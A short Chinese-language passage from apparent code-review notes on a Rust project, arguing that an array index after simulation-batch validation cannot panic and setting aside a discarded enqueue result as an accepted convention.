    索引前 `SimulationBatch::new` 已 `validate()`（`crates/yunxi-core/src/world_model/simulation.rs:405-432`，
    它不拒空数组，但两个调用点的候选都是**常量非空数组**且每次失败都提前 `?` 返回 None：
    `world_model.rs:1136-1152`、`:1198-1216`），因此 `results()[0]` 当前不可达 panic。
15. **`lib.rs:463` 的 `let _ = bridge.enqueue_group_observation(event)`**：上一轮已记为项目接受的
    口径（`lib.rs:461/686/721/831` 同形），不重复上报。
